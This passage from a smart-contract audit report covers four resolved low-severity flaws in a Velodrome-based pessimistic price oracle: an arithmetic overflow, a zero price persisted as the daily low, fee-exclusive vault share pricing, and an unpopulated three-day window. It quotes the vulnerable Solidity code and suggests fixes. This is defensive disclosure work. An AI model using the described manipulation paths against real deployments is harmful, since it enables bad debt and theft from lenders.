    } else if (token1Feed != address(0)) {
      price1 = getChainlinkPrice(1); // returned with 8 decimals
      // get twap price for token0. this is the amount of token0 we would get from 0.01 token1
      price0 = (price1 * decimals0) / (getTwapPrice(token1, decimals1 / 100) * 100);
```
</details>

  - `getTokenPrices()`

### Recommendation
Preserve additional precision through the stable LP formula by avoiding the early floor operation. Instead of computing `mulWadDown(a, b)` separately, rearrange the expression to maintain full precision until after the fourth root. For example, restructure the calculation to use `mulDivDownFullPrecision` directly with the cubed prices and appropriate scaling, or defer rounding until the final division by total supply. 

If the oracle is not intended to support sub-millidollar stable pools, add explicit deployment-time validation that rejects configurations where the geometric mean of initial token prices falls below a documented threshold. Add regression tests that exercise the pricing function with token prices just below and above the $0.001 geometric-mean boundary to verify that the formula returns nonzero results for all valid pool states.

<a id="l-06-stable-single-feed-twap-can-revert-on-very-large-reserve-observations"></a>

## <span style="color:#3b82f6; font-weight:700;">L-06</span> Stable single-feed TWAP can revert on very large reserve observations

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

Severity: <span style="color:#3b82f6; font-weight:600;">Low</span> ≈ Impact: <span style="color:#eab308; font-weight:600;">Medium</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
When a Velodrome stable pool is configured with exactly one Chainlink feed, the oracle derives the unfed token's price through a no-slippage TWAP path that computes marginal outputs from historical reserves. The stable-curve derivative calculation uses checked fixed-point arithmetic with cubic terms that can overflow for very large normalized reserves, causing all dependent price reads to revert until the offending observations age out of the sampled window.

### Description
The oracle's `getTokenPrices()` function calls `getTwapPrice()` when only one of the two pool tokens has a Chainlink feed configured. For stable pools, `getTwapPrice()` samples Velodrome observation-derived average reserves and passes them to `_getMarginalAmountOut()` at `PessimisticVeloSingleOracle.sol:339`. The marginal-output calculation normalizes both reserves to 18 decimals, then evaluates the stable-curve derivative at those reserves via `_stableDerivative()` at `PessimisticVeloSingleOracle.sol:467-468`.

The `_stableDerivative()` function at `PessimisticVeloSingleOracle.sol:517-520` materializes cubic fixed-point terms using checked `mulWadDown()` multiplications and checked Solidity addition:

```solidity
derivative = 3 * mulWadDown(x0, mulWadDown(y, y))
  + mulWadDown(mulWadDown(x0, x0), x0);
```

For balanced 18-decimal-normalized reserves, the first intermediate product `mulWadDown(y, y)` or the subsequent triple product begins to overflow at approximately 4.87×10¹³ whole tokens. When any sampled observation contains reserves that exceed this threshold, the checked arithmetic reverts. The revert propagates through `getTwapPrice()`, `getTokenPrices()`, `_getFairReservesPricing()`, and operator `updatePrice()` calls, blocking all fresh price reads and preventing operators from refreshing the pessimistic daily lows until the overflowing observation exits the TWAP window.

The vulnerable path is only active when the pool is stable and exactly one token has a Chainlink feed. If both tokens have feeds, `getTokenPrices()` directly reads both Chainlink prices and never enters `getTwapPrice()`. Dual-feed deployments are unaffected.

### Impact Explanation
Affected single-feed stable-pool oracles lose availability for the duration of the TWAP observation window. Fresh current LP pricing and operator `updatePrice()` calls revert immediately. Non-pessimistic pool and vault price reads fail. Downstream pessimistic consumers that rely on cached daily lows experience stale pricing once operators can no longer refresh stored lows. This can block protocol price refreshes, borrowing operations, liquidations, or force fail-closed behavior in collateral modules.

### Likelihood Explanation
The vulnerable configuration requires a trusted deployer to select a stable pool with exactly one Chainlink feed. An attacker must then supply or donate liquidity sufficient to push normalized reserves above the overflow threshold in sampled observations. For canonical stablecoin or ETH-derivative pools, the required reserve magnitudes are economically prohibitive or supply-limited. The issue is plausible only for unusual future deployments involving high-nominal-supply or low-value tokens.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:323-345](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L323-L345)

</summary>

```solidity
  function getTwapPrice(address _token, uint256 _tokenAmount) public view returns (uint256 twapPrice) {
    IVeloPool poolContract = IVeloPool(pool);

    uint256 length = poolContract.observationLength() - 1;
    uint256 i = length - points;

    for (; i < length;) {
      IVeloPool.Observation memory nextObservation = poolContract.observations(i + 1);
      IVeloPool.Observation memory currentObservation = poolContract.observations(i);
      uint256 timeElapsed = nextObservation.timestamp - currentObservation.timestamp;
      uint256 reserve0Average =
        (nextObservation.reserve0Cumulative - currentObservation.reserve0Cumulative) / timeElapsed;
      uint256 reserve1Average =
        (nextObservation.reserve1Cumulative - currentObservation.reserve1Cumulative) / timeElapsed;

      twapPrice += _getMarginalAmountOut(_token, _tokenAmount, reserve0Average, reserve1Average);

      unchecked {
        i++;
      }
    }

    twapPrice /= points;
```
</details>

  - `getTwapPrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:349-363](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L349-L363)

</summary>

```solidity
  function getTokenPrices() public view returns (uint256 price0, uint256 price1) {
    // check if we have chainlink feeds or TWAP for each token
    if (token0Feed != address(0)) {
      price0 = getChainlinkPrice(0); // returned with 8 decimals
      if (token1Feed != address(0)) {
        price1 = getChainlinkPrice(1); // returned with 8 decimals
      } else {
        // get twap price for token1. this is the amount of token1 we would get from 0.01 token0
        price1 = (price0 * decimals1) / (getTwapPrice(token0, decimals0 / 100) * 100);
      }
    } else if (token1Feed != address(0)) {
      price1 = getChainlinkPrice(1); // returned with 8 decimals
      // get twap price for token0. this is the amount of token0 we would get from 0.01 token1
      price0 = (price1 * decimals0) / (getTwapPrice(token1, decimals1 / 100) * 100);
    }
```
</details>

  - `getTokenPrices()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:431-445](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L431-L445)

</summary>

```solidity
  function _getFairReservesPricing(address _pool) internal view returns (uint256 fairReservesPricing) {
    // get what we need to calculate our reserves and pricing
    IVeloPool poolContract = IVeloPool(_pool);
    (uint256 reserve0, uint256 reserve1,) = poolContract.getReserves();

    // make sure our reserves are normalized to 18 decimals (looking at you, USDC)
    reserve0 = (reserve0 * DECIMALS) / decimals0;
    reserve1 = (reserve1 * DECIMALS) / decimals1;

    // pull our prices
    (uint256 price0, uint256 price1) = getTokenPrices();

    if (stable) {
      fairReservesPricing =
        _calculate_stable_lp_token_price(poolContract.totalSupply(), price0, price1, reserve0, reserve1, 8);
```
</details>

  - `_getFairReservesPricing()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:455-473](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L455-L473)

</summary>

```solidity
  function _getMarginalAmountOut(
    address _token,
    uint256 _amountIn,
    uint256 _reserve0,
    uint256 _reserve1
  ) internal view returns (uint256 amountOut) {
    bool tokenInIsToken0 = _token == token0;

    if (stable) {
      uint256 normalizedReserve0 = (_reserve0 * DECIMALS) / decimals0;
      uint256 normalizedReserve1 = (_reserve1 * DECIMALS) / decimals1;
      (uint256 reserveA, uint256 reserveB) =
        tokenInIsToken0 ? (normalizedReserve0, normalizedReserve1) : (normalizedReserve1, normalizedReserve0);
      uint256 normalizedAmountIn = (_amountIn * DECIMALS) / (tokenInIsToken0 ? decimals0 : decimals1);
      uint256 normalizedAmountOut = FixedPointMathLib.mulDivDown(
        normalizedAmountIn, _stableDerivative(reserveB, reserveA), _stableDerivative(reserveA, reserveB)
      );

      amountOut = (normalizedAmountOut * (tokenInIsToken0 ? decimals1 : decimals0)) / DECIMALS;
```
</details>

  - `_getMarginalAmountOut()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:517-520](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L517-L520)

</summary>

```solidity
  function _stableDerivative(uint256 x0, uint256 y) internal pure returns (uint256 derivative) {
    derivative = 3 * FixedPointMathLib.mulWadDown(x0, FixedPointMathLib.mulWadDown(y, y))
      + FixedPointMathLib.mulWadDown(FixedPointMathLib.mulWadDown(x0, x0), x0);
  }
```
</details>

  - `_stableDerivative()`

### Recommendation
Compute the stable derivative ratio without materializing overflowing cubic intermediate terms. Reduce both normalized reserves by a common scale factor before passing them to `_stableDerivative()`, then restore the correct ratio in the final `mulDivDown()` call at `PessimisticVeloSingleOracle.sol:468-469`. For example, if both `normalizedReserve0` and `normalizedReserve1` are scaled down by a factor `S`, the derivatives scale by `S²`, and the ratio `_stableDerivative(reserveB, reserveA) / _stableDerivative(reserveA, reserveB)` remains unchanged.

Alternatively, reformulate `_stableDerivative()` to use full-precision multiplication and division that preserve the ratio without overflowing. For instance, factor common powers before multiplication or apply a bounded representation after reducing inputs by shared magnitude.

Add regression tests covering large-reserve stable single-feed TWAP observations, not only the existing fair-reserve LP pricing tests, to ensure robustness across the full range of supported pool configurations.

<a id="l-07-twap-derived-zero-token-price-can-be-persisted-as-a-daily-low"></a>

## <span style="color:#3b82f6; font-weight:700;">L-07</span> TWAP-derived zero token price can be persisted as a daily low

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

Severity: <span style="color:#3b82f6; font-weight:600;">Low</span> ≈ Impact: <span style="color:#eab308; font-weight:600;">Medium</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
The oracle derives missing token prices from Velodrome pool TWAP observations and integer division, which can round to zero when the TWAP quote is large enough. This zero price is not rejected and can be recorded as a daily low for pessimistic pricing, causing downstream consumers to read a zero collateral price until the oracle window advances or a later valid operator update overwrites the zero low.

### Description
`PessimisticVeloSingleOracle` supports one-feed Velodrome pools by deriving the missing token price from a TWAP-implied quote and a known Chainlink price. In `getTokenPrices()`, the derived price calculation performs integer division: `price_missing = (price_fed * decimals_missing) / (getTwapPrice(fedToken, decimals_fed / 100) * 100)`. When the TWAP quote is sufficiently large relative to the oracle's 8-decimal precision, this division rounds down to exactly zero even though both input prices are positive. For example, if the fed token trades at $1 and the pool TWAP returns more than `1_000_000e18` units of an 18-decimal missing token for the fixed 0.01-token probe, the derived price falls below one 8-decimal unit and becomes zero.

The zero price propagates through the LP pricing formulas without rejection. For stable pools, `_calculate_stable_lp_token_price()` at `src/contracts/oracles/PessimisticVeloSingleOracle.sol:482-505` computes a cubed-price product `a * b` that equals zero when either token price is zero, causing the fair reserve calculation to collapse to zero. For volatile pools, the square-root formula similarly yields zero when one price is zero. `_updatePrice()` then increments `dailyUpdates[currentDay()]` and stores `dailyLow[currentDay()] = 0` without validating that the computed price is nonzero.

`_getAdjustedPrice()` treats zero as a missing-data sentinel only for comparison days (yesterday and the day before). It uses `dailyUpdates[day] > 0` to confirm that the selected day has been updated, and then returns `dailyLow[day]` directly. When that stored low is zero, the function returns zero as if it were a valid pessimistic price. This contrasts with the oracle's handling of Chainlink prices, which are explicitly rejected when nonpositive. Because `_updatePrice()` treats `dailyLow == 0` as unset when deciding whether to replace it with a new current price, a subsequent operator update during normal pool conditions can overwrite the zero low within the same day. However, until that happens, pessimistic reads return zero.

### Impact Explanation
The verified in-scope impact is corruption of the pessimistic oracle state for a one-feed Velodrome pool. A manipulated TWAP can make the missing token's derived price round to zero, and an operator update can make pessimistic reads return zero until a later nonzero update overwrites that day's zero low or the window rolls forward. Known in-repository Velo vault relayers reject a resulting zero final price, so automatic liquidation through those adapters is not verified. The realistic impact is temporary collateral-oracle unavailability or stale downstream prices, with worse outcomes only for consumers that accept zero as a valid price.

### Likelihood Explanation
Exploitation requires a one-feed deployment, a large sustained TWAP distortion so that a positive implied token value falls below the oracle's 8-decimal precision, and an approved operator calling `updatePrice()` during the manipulated window. This can be plausible for thin or very low-value missing-feed assets but is costly or unrealistic for deep, well-arbitraged intended collateral pools.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:323-364](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L323-L364)

</summary>

```solidity
  function getTwapPrice(address _token, uint256 _tokenAmount) public view returns (uint256 twapPrice) {
    IVeloPool poolContract = IVeloPool(pool);

    uint256 length = poolContract.observationLength() - 1;
    uint256 i = length - points;

    for (; i < length;) {
      IVeloPool.Observation memory nextObservation = poolContract.observations(i + 1);
      IVeloPool.Observation memory currentObservation = poolContract.observations(i);
      uint256 timeElapsed = nextObservation.timestamp - currentObservation.timestamp;
      uint256 reserve0Average =
        (nextObservation.reserve0Cumulative - currentObservation.reserve0Cumulative) / timeElapsed;
      uint256 reserve1Average =
        (nextObservation.reserve1Cumulative - currentObservation.reserve1Cumulative) / timeElapsed;

      twapPrice += _getMarginalAmountOut(_token, _tokenAmount, reserve0Average, reserve1Average);

      unchecked {
        i++;
      }
    }

    twapPrice /= points;
  }

  // by default we use 0.01 tokens in this function to more accurately price small pools
  function getTokenPrices() public view returns (uint256 price0, uint256 price1) {
    // check if we have chainlink feeds or TWAP for each token
    if (token0Feed != address(0)) {
      price0 = getChainlinkPrice(0); // returned with 8 decimals
      if (token1Feed != address(0)) {
        price1 = getChainlinkPrice(1); // returned with 8 decimals
      } else {
        // get twap price for token1. this is the amount of token1 we would get from 0.01 token0
        price1 = (price0 * decimals1) / (getTwapPrice(token0, decimals0 / 100) * 100);
      }
    } else if (token1Feed != address(0)) {
      price1 = getChainlinkPrice(1); // returned with 8 decimals
      // get twap price for token0. this is the amount of token0 we would get from 0.01 token1
      price0 = (price1 * decimals0) / (getTwapPrice(token1, decimals1 / 100) * 100);
    }
  }
```
</details>

  - `getTwapPrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:379-394](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L379-L394)

</summary>

```solidity
  // internal logic to update our stored daily low pool prices
  function _updatePrice() internal {
    // get current fair reserves pricing
    uint256 currentPrice = _getFairReservesPricing(pool);

    // increment our counter whether we store the price or not
    uint256 day = currentDay();
    dailyUpdates[day] += 1;

    // store price if it's today's low
    uint256 todaysLow = dailyLow[day];
    if (todaysLow == 0 || currentPrice < todaysLow) {
      dailyLow[day] = currentPrice;
      emit RecordDailyLow(currentPrice);
    }
  }
```
</details>

  - `getTokenPrices()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:413-428](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L413-L428)

</summary>

```solidity
    // get today's low
    uint256 todaysLow = dailyLow[day];

    // get yesterday's low
    uint256 yesterdaysLow = dailyLow[day - 1];

    // calculate price based on two-day low
    adjustedPrice = todaysLow > yesterdaysLow && yesterdaysLow > 0 ? yesterdaysLow : todaysLow;

    // if using three-day low, compare again
    if (useThreeDayLow) {
      uint256 dayBeforeYesterdaysLow = dailyLow[day - 2];
      adjustedPrice =
        adjustedPrice > dayBeforeYesterdaysLow && dayBeforeYesterdaysLow > 0 ? dayBeforeYesterdaysLow : adjustedPrice;
    }
  }
```
</details>

  - `_updatePrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:431-452](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L431-L452)

</summary>

```solidity
  function _getFairReservesPricing(address _pool) internal view returns (uint256 fairReservesPricing) {
    // get what we need to calculate our reserves and pricing
    IVeloPool poolContract = IVeloPool(_pool);
    (uint256 reserve0, uint256 reserve1,) = poolContract.getReserves();

    // make sure our reserves are normalized to 18 decimals (looking at you, USDC)
    reserve0 = (reserve0 * DECIMALS) / decimals0;
    reserve1 = (reserve1 * DECIMALS) / decimals1;

    // pull our prices
    (uint256 price0, uint256 price1) = getTokenPrices();

    if (stable) {
      fairReservesPricing =
        _calculate_stable_lp_token_price(poolContract.totalSupply(), price0, price1, reserve0, reserve1, 8);
    } else {
      uint256 k = FixedPointMathLib.sqrt(reserve0 * reserve1); // xy = k, p0r0' = p1r1', this is in 1e18
      uint256 p = FixedPointMathLib.sqrt(price0 * 1e16 * price1); // boost this to 1e16 to give us more precision

      // we want k and total supply to have same number of decimals so price has decimals of chainlink oracle
      fairReservesPricing = (2 * p * k) / (1e8 * poolContract.totalSupply());
    }
```
</details>

  - `_getAdjustedPrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:482-505](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L482-L505)

</summary>

```solidity
  function _calculate_stable_lp_token_price(
    uint256 total_supply,
    uint256 price0,
    uint256 price1,
    uint256 reserve0,
    uint256 reserve1,
    uint256 priceDecimals
  ) internal pure returns (uint256) {
    uint256 k = _getK(reserve0, reserve1);
    // fair_reserves = ( (k * (price0 ** 3) * (price1 ** 3)) )^(1/4) / ((price0 ** 2) + (price1 ** 2));
    price0 *= 1e18 / (10 ** priceDecimals); // convert to 18 dec
    price1 *= 1e18 / (10 ** priceDecimals);
    uint256 a = FixedPointMathLib.rpow(price0, 3, 1e18); // keep same decimals as chainlink
    uint256 b = FixedPointMathLib.rpow(price1, 3, 1e18);
    uint256 c = FixedPointMathLib.rpow(price0, 2, 1e18);
    uint256 d = FixedPointMathLib.rpow(price1, 2, 1e18);

    uint256 fair = FixedPointMathLib.mulDivDownFullPrecision(k, FixedPointMathLib.mulWadDown(a, b), c + d);

    // each sqrt divides the num decimals by 2. So need to replenish the decimals midway through with another 1e18
    uint256 frth_fair = FixedPointMathLib.sqrt(FixedPointMathLib.sqrt(fair * 1e18) * 1e18); // number of decimals is 18

    return 2 * ((frth_fair * (10 ** priceDecimals)) / total_supply); // converts to chainlink decimals
  }
```
</details>

  - `_calculate_stable_lp_token_price()`

<details>
<summary>

[src/libraries/FixedPointMathLib.sol:59-98](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/libraries/FixedPointMathLib.sol#L59-L98)

</summary>

```solidity
  /// @notice Calculates floor(x * y / denominator) with full precision.
  /// @dev Adapted from Uniswap V3 FullMath.mulDiv.
  function mulDivDownFullPrecision(uint256 x, uint256 y, uint256 denominator) internal pure returns (uint256 z) {
    /// @solidity memory-safe-assembly
    assembly {
      let mm := mulmod(x, y, not(0))
      let prod0 := mul(x, y)
      let prod1 := sub(sub(mm, prod0), lt(mm, prod0))

      switch prod1
      case 0 {
        if iszero(denominator) { revert(0, 0) }
        z := div(prod0, denominator)
      }
      default {
        if iszero(gt(denominator, prod1)) { revert(0, 0) }

        let remainder := mulmod(x, y, denominator)
        prod1 := sub(prod1, gt(remainder, prod0))
        prod0 := sub(prod0, remainder)

        let twos := and(denominator, sub(0, denominator))
        denominator := div(denominator, twos)
        prod0 := div(prod0, twos)

        twos := add(div(sub(0, twos), twos), 1)
        prod0 := or(prod0, mul(prod1, twos))

        let inverse := xor(mul(3, denominator), 2)
        inverse := mul(inverse, sub(2, mul(denominator, inverse)))
        inverse := mul(inverse, sub(2, mul(denominator, inverse)))
        inverse := mul(inverse, sub(2, mul(denominator, inverse)))
        inverse := mul(inverse, sub(2, mul(denominator, inverse)))
        inverse := mul(inverse, sub(2, mul(denominator, inverse)))
        inverse := mul(inverse, sub(2, mul(denominator, inverse)))

        z := mul(prod0, inverse)
      }
    }
  }
```
</details>

  - `mulDivDownFullPrecision()`

<details>
<summary>

[src/libraries/FixedPointMathLib.sol:100-175](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/libraries/FixedPointMathLib.sol#L100-L175)

</summary>

```solidity
  function rpow(uint256 x, uint256 n, uint256 scalar) internal pure returns (uint256 z) {
    /// @solidity memory-safe-assembly
    assembly {
      switch x
      case 0 {
        switch n
        case 0 {
          // 0 ** 0 = 1
          z := scalar
        }
        default {
          // 0 ** n = 0
          z := 0
        }
      }
      default {
        switch mod(n, 2)
        case 0 {
          // If n is even, store scalar in z for now.
          z := scalar
        }
        default {
          // If n is odd, store x in z for now.
          z := x
        }

        // Shifting right by 1 is like dividing by 2.
        let half := shr(1, scalar)

        for {
          // Shift n right by 1 before looping to halve it.
          n := shr(1, n)
        } n {
          // Shift n right by 1 each iteration to halve it.
          n := shr(1, n)
        } {
          // Revert immediately if x ** 2 would overflow.
          // Equivalent to iszero(eq(div(xx, x), x)) here.
          if shr(128, x) { revert(0, 0) }

          // Store x squared.
          let xx := mul(x, x)

          // Round to the nearest number.
          let xxRound := add(xx, half)

          // Revert if xx + half overflowed.
          if lt(xxRound, xx) { revert(0, 0) }

          // Set x to scaled xxRound.
          x := div(xxRound, scalar)

          // If n is even:
          if mod(n, 2) {
            // Compute z * x.
            let zx := mul(z, x)

            // If z * x overflowed:
            if iszero(eq(div(zx, x), z)) {
              // Revert if x is non-zero.
              if iszero(iszero(x)) { revert(0, 0) }
            }

            // Round to the nearest number.
            let zxRound := add(zx, half)

            // Revert if zx + half overflowed.
            if lt(zxRound, zx) { revert(0, 0) }

            // Return properly scaled zxRound.
            z := div(zxRound, scalar)
          }
        }
      }
    }
  }
```
</details>

  - `rpow()`

### Recommendation
Validate derived token prices and LP prices before storing them as daily lows. After computing a missing token price in `getTokenPrices()`, require it to be greater than zero:

```solidity
function getTokenPrices() public view returns (uint256 price0, uint256 price1) {
  if (token0Feed != address(0)) {
    price0 = getChainlinkPrice(0);
    if (token1Feed != address(0)) {
      price1 = getChainlinkPrice(1);
    } else {
      price1 = (price0 * decimals1) / (getTwapPrice(token0, decimals0 / 100) * 100);
      if (price1 == 0) revert InvalidDerivedPrice();
    }
  } else if (token1Feed != address(0)) {
    price1 = getChainlinkPrice(1);
    price0 = (price1 * decimals0) / (getTwapPrice(token1, decimals1 / 100) * 100);
    if (price0 == 0) revert InvalidDerivedPrice();
  }
}
```

In `_updatePrice()`, only increment `dailyUpdates` and write `dailyLow` after validating that the computed price is nonzero:

```solidity
function _updatePrice() internal {
  uint256 currentPrice = _getFairReservesPricing(pool);
  if (currentPrice == 0) revert InvalidLpPrice();

  uint256 day = currentDay();
  dailyUpdates[day] += 1;

  uint256 todaysLow = dailyLow[day];
  if (todaysLow == 0 || currentPrice < todaysLow) {
    dailyLow[day] = currentPrice;
    emit RecordDailyLow(currentPrice);
  }
}
```

In `_getAdjustedPrice()`, treat a zero daily low as missing for the selected day as well as comparison days, and revert if no nonzero low exists in the configured window. This prevents the oracle from returning zero as a valid pessimistic price while preserving the ability for a later valid update to replace a zero low during the same day.

<a id="l-08-erc4626-vault-shares-can-be-overvalued-by-fee-exclusive-conversion"></a>

## <span style="color:#3b82f6; font-weight:700;">L-08</span> ERC4626 vault shares can be overvalued by fee-exclusive conversion

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

Severity: <span style="color:#3b82f6; font-weight:600;">Low</span> ≈ Impact: <span style="color:#eab308; font-weight:600;">Medium</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
The `getCurrentVaultPriceV3()` function uses `convertToAssets()` to price ERC4626 vault shares, which returns a fee-exclusive accounting value rather than the actual redeemable amount. For vaults that charge redemption fees, this can overstate collateral value relative to the LP tokens liquidators will recover, potentially enabling borrowers to extract excess debt when the ignored fee exceeds collateralization buffers.

### Description
The oracle prices Yearn V3 vault shares in `PessimisticVeloSingleOracle.sol:217-228` by verifying that `vault.asset()` equals the configured Velodrome pool, then multiplying the LP price by `vault.convertToAssets(DECIMALS)` where `DECIMALS` is fixed at `10 ** 18`. Under the ERC4626 standard, `convertToAssets()` provides an idealized average-share conversion that must exclude fees, while `previewRedeem()` returns the fee-inclusive amount a caller would receive from an actual redemption.

When a fee-bearing ERC4626 vault is listed through this pricing function, the oracle reports the gross LP backing per share without accounting for the redemption cost. Borrowers can deposit vault shares as collateral and borrow against the inflated oracle value. Upon liquidation or position settlement, however, redeemed shares yield only the fee-reduced LP amount. If the ignored fee is material relative to the collateralization and liquidation buffer, the seized collateral may be insufficient to cover the outstanding debt, leaving bad debt in the protocol.

The function includes no validation that `previewRedeem(shareUnit) >= convertToAssets(shareUnit)` or that the vault is fee-free. While the repository contains no in-repo lending consumer demonstrating end-to-end harm, any downstream integration that lists a fee-bearing vault through this oracle would inherit the overvaluation risk.

### Impact Explanation
Vault shares can be materially overvalued relative to the LP tokens liquidators recover after redemption fees. When a fee-bearing vault is listed and the ignored fee is large enough to overcome collateral buffers, borrowers can extract excess debt against phantom collateral value. Liquidators may rationally avoid positions that appear solvent at the oracle price but become insolvent after the redemption fee is deducted, allowing bad debt to accrue.

### Likelihood Explanation
The vulnerable calculation is publicly callable but view-only; realistic exploitation requires a downstream integration to list a fee-bearing ERC4626 vault whose `asset()` is the Velodrome LP token. That listing decision is governed rather than attacker-controlled at exploit time, and the code under review does not confirm that intended Yearn V3 vaults have material redemption fees. Once such a vault is listed, any borrower can exploit the overvaluation by depositing shares and borrowing against the inflated price.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:217-228](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L217-L228)

</summary>

```solidity
  function getCurrentVaultPriceV3(address _vault, bool _usePessimisticPricing) external view returns (uint256) {
    IERC4626 vault = IERC4626(_vault);
    address _pool = vault.asset();
    if (_pool != pool) {
      revert WrongVaultForPool();
    }

    if (_usePessimisticPricing) {
      return (_getAdjustedPrice(_pool) * vault.convertToAssets(DECIMALS)) / DECIMALS;
    } else {
      return (_getFairReservesPricing(_pool) * vault.convertToAssets(DECIMALS)) / DECIMALS;
    }
```
</details>

  - `getCurrentVaultPriceV3()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:91-94](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L91-L94)

</summary>

```solidity
  string public constant apiVersion = '3.0.0a';

  // our pool/LP token decimals, just in case velodrome has weird pools in the future with different decimals
  uint256 internal constant DECIMALS = 10 ** 18;
```
</details>

  - `DECIMALS`

### Recommendation
Price the net redeemable amount rather than the gross accounting amount by calling `vault.previewRedeem(10 ** vault.decimals())` instead of `convertToAssets(DECIMALS)`. This change ensures withdrawal fees are reflected in the collateral value liquidators can recover:

```diff
- return (_getAdjustedPrice(_pool) * vault.convertToAssets(DECIMALS)) / DECIMALS;
+ uint256 shareUnit = 10 ** vault.decimals();
+ return (_getAdjustedPrice(_pool) * vault.previewRedeem(shareUnit)) / shareUnit;
```

Apply the same substitution in the non-pessimistic branch. Alternatively, if the protocol intentionally supports only fee-free Yearn V3 vaults, enforce that invariant in a vault adapter or allowlist by verifying `previewRedeem(shareUnit) == convertToAssets(shareUnit)` and rejecting vaults where the fee-inclusive redemption is materially lower. This prevents fee-bearing vaults from silently producing inflated collateral prices.

<a id="l-09-three-day-pessimistic-pricing-can-return-before-the-three-day-window-is-populated"></a>

## <span style="color:#3b82f6; font-weight:700;">L-09</span> Three-day pessimistic pricing can return before the three-day window is populated

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

Severity: <span style="color:#3b82f6; font-weight:600;">Low</span> ≈ Impact: <span style="color:#eab308; font-weight:600;">Medium</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
The oracle's three-day pessimistic mode can return a valid price immediately after the first daily update, even when the required three-day observation window is not fully populated. This allows collateral pricing to rely on single-day or incomplete historical data while signaling that the safer three-day mode is active, potentially enabling excess borrowing or delayed liquidation if that initial recorded low is inflated.

### Description
The `_getAdjustedPrice()` function in `PessimisticVeloSingleOracle.sol:358-438` implements pessimistic pricing by selecting the minimum daily low across a configured lookback window. When `useThreeDayLow` is enabled, the function is intended to compare lows across three consecutive day buckets to enforce manipulation resistance through multi-day observation coverage.

In practice, the function selects today's day bucket as an anchor, falling back to yesterday if today has no updates (`dailyUpdates[day] == 0`). It then compares `dailyLow[day]`, `dailyLow[day - 1]`, and optionally `dailyLow[day - 2]` when three-day mode is active. However, the comparison logic treats zero-valued entries as nonexistent by only using a low when `yesterdaysLow > 0` or `dayBeforeYesterdaysLow > 0`. Missing historical lows default to zero storage slots and are skipped rather than invalidating the read.

The `setUseThreeDayLow()` function at line 524 toggles the mode by flipping a boolean without verifying that the prior two day buckets contain recorded observations. Similarly, after deployment or an operator outage that leaves day buckets unpopulated, the first successful `updatePrice()` call records a `dailyLow` for the current day. Because `dailyUpdates[day] > 0` is satisfied, `_getAdjustedPrice()` immediately returns that single-day low as a valid three-day pessimistic price.

The contract-level documentation describes three-day mode as ensuring all observations span at least 24 hours, jumping from a two-second minimum coverage in two-day mode to 24-hour minimum coverage in three-day mode. The implementation does not enforce this temporal requirement when the window is unpopulated. Downstream consumers such as the Velo vault relayer call `getCurrentPoolPrice(true)` at line 258 and receive a successful price read without any indication that the three-day window remains incomplete.

The operator-only `updatePrice()` function at line 368 increments `dailyUpdates[day]` and stores the current fair reserves price if it is lower than the existing `dailyLow[day]`. An attacker cannot directly call this function or enable three-day mode, but can influence the LP price observed by `_getFairReservesPricing()` through market manipulation, particularly for pools with TWAP-derived pricing components. If the first recorded low after mode enablement or a gap is artificially high, the protocol continues to use that value as the pessimistic anchor until subsequent updates establish a lower minimum.

### Impact Explanation
